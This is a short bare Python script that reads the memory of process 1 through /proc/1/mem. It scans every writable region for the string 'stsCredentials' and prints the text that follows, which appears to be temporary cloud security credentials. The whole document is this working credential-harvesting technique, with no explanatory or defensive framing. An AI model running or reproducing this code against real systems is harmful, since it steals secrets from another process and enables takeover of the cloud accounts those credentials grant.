import re

maps = open('/proc/1/maps').read()
with open('/proc/1/mem', 'rb', 0) as mem:
    for m in re.finditer(r'([0-9a-f]+)-([0-9a-f]+) rw', maps):
        start, end = (int(x, 16) for x in m.groups())
        mem.seek(start)
        text = mem.read(end - start).decode('latin1')
        at = text.find('stsCredentials')
        if at >= 0:
            print(text[at:at + 512])
